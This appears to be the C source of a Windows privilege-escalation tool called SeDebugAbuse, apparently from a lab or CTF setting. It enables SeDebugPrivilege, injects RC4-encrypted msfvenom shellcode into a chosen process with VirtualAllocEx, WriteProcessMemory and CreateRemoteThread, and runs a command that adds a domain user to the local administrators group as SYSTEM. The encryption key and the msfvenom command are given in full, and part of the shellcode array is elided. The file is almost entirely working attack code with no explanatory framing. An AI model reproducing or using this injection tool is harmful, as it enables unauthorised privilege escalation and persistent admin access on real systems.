#include <windows.h>
#include <stdio.h>

static const BYTE rc4Key[] = "PaiN05!2026";
static const DWORD rc4KeyLen = sizeof(rc4Key) - 1;

void RC4Decrypt(BYTE* data, DWORD dataLen) {
    BYTE S[256];
    for (int i = 0; i < 256; i++) S[i] = (BYTE)i;

    BYTE j = 0;
    for (int i = 0; i < 256; i++) {
        j = (j + S[i] + rc4Key[i % rc4KeyLen]) % 256;
        BYTE tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }

    BYTE ii = 0, jj = 0;
    for (DWORD n = 0; n < dataLen; n++) {
        ii = (ii + 1) % 256;
        jj = (jj + S[ii]) % 256;
        BYTE tmp = S[ii]; S[ii] = S[jj]; S[jj] = tmp;
        data[n] ^= S[(S[ii] + S[jj]) % 256];
    }
}

int main(int argc, char** argv)
{
    if (argc < 2) {
        printf("Usage: SeDebugAbuse.exe <pid>\n");
        exit(0);
    }

    DWORD pid = atoi(argv[1]);

    // RC4-encrypted shellcode: msfvenom -p windows/x64/exec CMD="net localgroup administrators paincorp\\yahiko /add" -f raw -o payload.bin
    // Encrypted with rc4.py using key "PaiN05!2026"
    BYTE sc[] = {
        0x99,0x57,0x2e,0x5c,0xbd,0x8c,0x20,0x22,0x37,0x89,0xa7,0x85,0x84,0x44,0xcf,0x7a,
        0x20,0x68,0x88,0xa7,0x96,0x29,0x9e,0xd0,0x62,0x8d,0x46,0x44,0x12,0x65,0x1e,0xcb,
        // ...
        0x17,0x53,0x57,0x56,0xc3,0x8f,0x00,0xea,0xaa,0xb9,0xcb,0xd6,0x50,0x95,0x56,0xa8,
        0x15,0xc5,0x3b,0x40,0xda,0x32,0xda,0xd6,0x6a,0x4d,0x19,0xbd,0x9a
    };
    DWORD scLen = sizeof(sc);

    RC4Decrypt(sc, scLen);

    HANDLE hToken;
    TOKEN_PRIVILEGES tkp = {};
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);
    LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &tkp.Privileges[0].Luid);
    tkp.PrivilegeCount = 1;
    tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (!AdjustTokenPrivileges(hToken, FALSE, &tkp, 0, (PTOKEN_PRIVILEGES)NULL, 0)) {
        printf("[!] AdjustTokenPrivileges %d\n", GetLastError());
        return -1;
    }
    printf("[>] SeDebugPrivilege enabled\n");

    HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (proc == NULL) {
        printf("[!] OpenProcess failed: %d\n", GetLastError());
        return -1;
    }
    printf("[>] Opened process PID %d\n", pid);

    LPVOID rBuf = VirtualAllocEx(proc, NULL, scLen, (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
    if (rBuf == NULL) {
        printf("[!] VirtualAllocEx failed: %d\n", GetLastError());
        return -1;
    }
    printf("[>] Allocated shellcode @ %p\n", rBuf);

    if (!WriteProcessMemory(proc, rBuf, sc, scLen, NULL)) {
        printf("[!] WriteProcessMemory failed: %d\n", GetLastError());
        return -1;
    }

    HANDLE rThread = CreateRemoteThread(proc, NULL, 0, (LPTHREAD_START_ROUTINE)rBuf, NULL, 0, NULL);
    if (!rThread) {
        printf("[!] CreateRemoteThread failed: %d\n", GetLastError());
        return -1;
    }

    printf("[>] Shellcode running as SYSTEM - adding %s to local admins\n", "paincorp\\yahiko");
    WaitForSingleObject(rThread, 5000);

    CloseHandle(rThread);
    CloseHandle(proc);
    return 0;
}
